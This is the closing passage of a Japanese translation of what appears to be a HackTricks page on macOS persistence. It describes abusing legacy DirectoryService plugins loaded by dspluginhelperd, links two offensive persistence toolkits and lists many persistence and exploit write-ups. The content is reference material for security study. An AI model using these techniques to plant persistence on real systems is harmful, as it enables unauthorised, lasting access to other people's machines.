  - **トリガー：** Open Directoryが必要とすると、`dspluginhelperd`が条件を満たす設定済みプラグインを読み込みます。[Appleのプラグイン実行時ガイド](https://developer.apple.com/library/archive/documentation/Networking/Conceptual/Open_Dir_Plugin/RuntimeEnviornment/RuntimeEnviornment.html)によると、起動時に読み込むよう設定されていないプラグインは、そのノードが開かれたときに遅延読み込みされる場合があります。

#### <span class="translation-source-anchor" id="description--exploitation-32"></span>説明と悪用

`dspluginhelperd`は、従来のDirectoryServiceプラグインバンドルをサポートします。悪意のあるプラグインは、従来のプラグインが受け入れられ有効化された場合、PAMやAuthorizationプラグインとは異なる、特権実行経路になり得ます。ディレクトリが存在するからといって、新たに作成したプラグインが次回の起動時に実行されることが証明されるわけではありません。macOS 26.5に付属するAppleの`dspluginhelperd(8)`および`opendirectoryd(8)`のマニュアルには、現在もこのヘルパーと従来の経路が記載されています。<sup>[[53]](#references)</sup>

macOS 26での読み取り専用の確認：`/Library/DirectoryServices/PlugIns`と`/usr/libexec/dspluginhelperd`が存在します。このテストでは、プラグインのインストール、設定、読み込みは行っていません。

## <span class="translation-source-anchor" id="persistence-techniques-and-tools"></span>永続化の手法とツール

- [https://github.com/cedowens/Persistent-Swift](https://github.com/cedowens/Persistent-Swift)
- [https://github.com/D00MFist/PersistentJXA](https://github.com/D00MFist/PersistentJXA)

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [2025年、インフォスティーラーの年](https://www.pentestpartners.com/security-blog/2025-the-year-of-the-infostealer/)
- [2] [定番のLaunchAgentsを超えて - 1 - シェルの起動ファイル](https://theevilbit.github.io/beyond/beyond_0001/)
- [3] [定番のLaunchAgentsを超えて - 18 - X11とXQuartz](https://theevilbit.github.io/beyond/beyond_0018/)
- [4] [定番のLaunchAgentsを超えて - 21 - 再度開かれるアプリケーション](https://theevilbit.github.io/beyond/beyond_0021/)
- [5] [定番のLaunchAgentsを超えて - 20 - Terminalの環境設定](https://theevilbit.github.io/beyond/beyond_0020/)
- [6] [定番のLaunchAgentsを超えて - 13 - オーディオプラグイン](https://theevilbit.github.io/beyond/beyond_0013/)
- [7] [Audio Unitプラグイン（SpecterOps）](https://posts.specterops.io/audio-unit-plug-ins-896d3434a882)
- [8] [LaunchAgentsのその先 - 12 - QuickLookプラグイン](https://theevilbit.github.io/beyond/beyond_0012/)
- [9] [LaunchAgentsのその先 - 22 - LoginHookとLogoutHook](https://theevilbit.github.io/beyond/beyond_0022/)
- [10] [LaunchAgentsのその先 - 4 - cronジョブ](https://theevilbit.github.io/beyond/beyond_0004/)
- [11] [LaunchAgentsのその先 - 2 - iTerm2の起動](https://theevilbit.github.io/beyond/beyond_0002/)
- [12] [LaunchAgentsのその先 - 7 - xbarプラグイン](https://theevilbit.github.io/beyond/beyond_0007/)
- [13] [LaunchAgentsのその先 - 8 - Hammerspoon](https://theevilbit.github.io/beyond/beyond_0008/)
- [14] [LaunchAgentsのその先 - 6 - SSHRC](https://theevilbit.github.io/beyond/beyond_0006/)
- [15] [LaunchAgentsのその先 - 3 - ログイン項目](https://theevilbit.github.io/beyond/beyond_0003/)
- [16] [LaunchAgentsのその先 - 14 - atrun](https://theevilbit.github.io/beyond/beyond_0014/)
- [17] [LaunchAgentsのその先 - 24 - フォルダアクション](https://theevilbit.github.io/beyond/beyond_0024/)
- [18] [macOSでの永続化に利用するフォルダアクション（SpecterOps）](https://posts.specterops.io/folder-actions-for-persistence-on-macos-8923f222343d)
- [19] [LaunchAgentsのその先 - 27 - Dockショートカット](https://theevilbit.github.io/beyond/beyond_0027/)
- [20] [LaunchAgentsのその先 - 17 - カラーピッカー](https://theevilbit.github.io/beyond/beyond_0017/)
- [21] [LaunchAgentsのその先 - 26 - Finder Syncプラグイン](https://theevilbit.github.io/beyond/beyond_0026/)
- [22] [「Mac File Opener」の永続化を分析する（Objective-See）](https://objective-see.org/blog/blog_0x11.html)
- [23] [LaunchAgentsのその先 - 16 - スクリーンセーバー](https://theevilbit.github.io/beyond/beyond_0016/)
- [24] [アクセスを維持する：macOSでの永続化に利用するスクリーンセーバー（SpecterOps）](https://posts.specterops.io/saving-your-access-d562bf5bf90b)
- [25] [LaunchAgentsのその先 - 11 - Spotlightインポーター](https://theevilbit.github.io/beyond/beyond_0011/)
- [26] [LaunchAgentsのその先 - 9 - 環境設定パネル](https://theevilbit.github.io/beyond/beyond_0009/)
- [27] [LaunchAgentsのその先 - 19 - 定期実行スクリプト](https://theevilbit.github.io/beyond/beyond_0019/)
- [28] [LaunchAgentsのその先 - 5 - プラuggable認証モジュール（PAM）](https://theevilbit.github.io/beyond/beyond_0005/)
- [29] [LaunchAgentsのその先 - 28 - 認証プラグイン](https://theevilbit.github.io/beyond/beyond_0028/)
- [30] [認証プラグインを利用した認証情報の継続的な窃取（SpecterOps）](https://posts.specterops.io/persistent-credential-theft-with-authorization-plugins-d17b34719d65)
- [31] [おなじみのLaunchAgentsを超えて - 30 - man設定ファイル - man.conf](https://theevilbit.github.io/beyond/beyond_0030/)
- [32] [おなじみのLaunchAgentsを超えて - 25 - Apache2モジュール](https://theevilbit.github.io/beyond/beyond_0025/)
- [33] [おなじみのLaunchAgentsを超えて - 31 - BSM監査フレームワーク](https://theevilbit.github.io/beyond/beyond_0031/)
- [34] [おなじみのLaunchAgentsを超えて - 23 - emond、イベント監視デーモン](https://theevilbit.github.io/beyond/beyond_0023/)
- [35] [おなじみのLaunchAgentsを超えて - 29 - amstoold](https://theevilbit.github.io/beyond/beyond_0029/)
- [36] [おなじみのLaunchAgentsを超えて - 15 - xsanctl](https://theevilbit.github.io/beyond/beyond_0015/)
- [37] [おなじみのLaunchAgentsを超えて - 10 - アプリケーションスクリプトファイル](https://theevilbit.github.io/beyond/beyond_0010/)
- [38] [おなじみのLaunchAgentsを超えて - 32 - Dockタイルプラグイン](https://theevilbit.github.io/beyond/beyond_0032/)
- [39] [おなじみのLaunchAgentsを超えて - 33 - ウィジェット](https://theevilbit.github.io/beyond/beyond_0033/)
- [40] [おなじみのLaunchAgentsを超えて - 34 - launchdの起動タスク](https://theevilbit.github.io/beyond/beyond_0034/)
- [41] [おなじみのLaunchAgentsを超えて - 35 - NVRAMを介した永続化（apple-trusted-trampoline）](https://theevilbit.github.io/beyond/beyond_0035/)
- [42] [OS Xでメールを使って永続化する（n00py）](https://www.n00py.io/2016/10/using-email-for-persistence-on-os-x/)
- [43] [Apple Mailのルールplistに対する不審な変更（Elastic）](https://www.elastic.co/guide/en/security/current/suspicious-apple-mail-rule-plist-modification.html)
- [44] [悪意のあるプロファイル - Macにとって最も深刻な脅威の一つ（Jamf）](https://www.jamf.com/blog/malicious-profiles-come/)
- [45] [Macマルウェアの技法 第1巻 - 第0x2章 永続化（dyld）](https://taomm.org/PDFs/vol1/CH%200x02%20Persistence.pdf)
- [46] [CVE-2024-44243の分析：カーネル拡張機能を介したmacOS SIPのバイパス（Microsoft）](https://www.microsoft.com/en-us/security/blog/2025/01/13/analyzing-cve-2024-44243-a-macos-system-integrity-protection-bypass-through-kernel-extensions/)
- [47] [Claude Codeのプロジェクトファイルを介したRCEとAPIトークンの窃取（CVE-2025-59536、Check Point）](https://research.checkpoint.com/2026/rce-and-api-token-exfiltration-through-claude-code-project-files-cve-2025-59536/)
- [48] [GitHub CopilotとCursorに新たな脆弱性 - ルールファイルのバックドア（Pillar Security）](https://www.pillar.security/blog/new-vulnerability-in-github-copilot-and-cursor-how-hackers-can-weaponize-code-agents)
- [49] [Chrome - 代替インストール方法（外部拡張機能）](https://developer.chrome.com/docs/extensions/how-to/distribute/install-extensions)
- [50] [MacのChromeでExtensionInstallForcelistを削除する（macsecurity.net）](https://macsecurity.net/view/492-extensioninstallforcelist-chrome-policy-mac)
- [51] [Sudoプラグインの作成について（sigma-star）](https://blog.sigma-star.io/2025/07/on-writing-sudo-plugins/)
- [52] [カスタムURLスキームを介したリモートMacのエクスプロイト（Objective-See）](https://objective-see.org/blog/blog_0x38.html)
- [53] [プラグインを悪用する2つのmacOS永続化手法（codecolorist）](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)
- [54] [CoreMediaIO DALの最小限の実装例（johnboiles）](https://github.com/johnboiles/coremediaio-dal-minimal-example)
- [55] [Sploitlight：SpotlightベースのmacOS TCC脆弱性を分析する（Microsoft）](https://www.microsoft.com/en-us/security/blog/2025/07/28/sploitlight-analyzing-a-spotlight-based-macos-tcc-vulnerability/)
- [56] [Python `site`モジュールのドキュメント（.pth / usercustomize / sitecustomize）](https://docs.python.org/3/library/site.html)
- [57] [SpotlightからApple Intelligenceへ — 0dayを悪用してmacOS AIを支えるデータを窃取する](https://objective-see.org/blog/blog_0x81.html)
- [58] [PEP 829 — パッケージ起動設定ファイル](https://peps.python.org/pep-0829/)
- [59] [Python 3.15 `site`のドキュメント — 起動時のエントリーポイント](https://docs.python.org/3.15/library/site.html)
- [60] [autorun-audit — PEP 829と`.start`ファイル](https://github.com/ag3ntsc4rn/autorun-audit)

{{#include ../banners/hacktricks-training.md}}
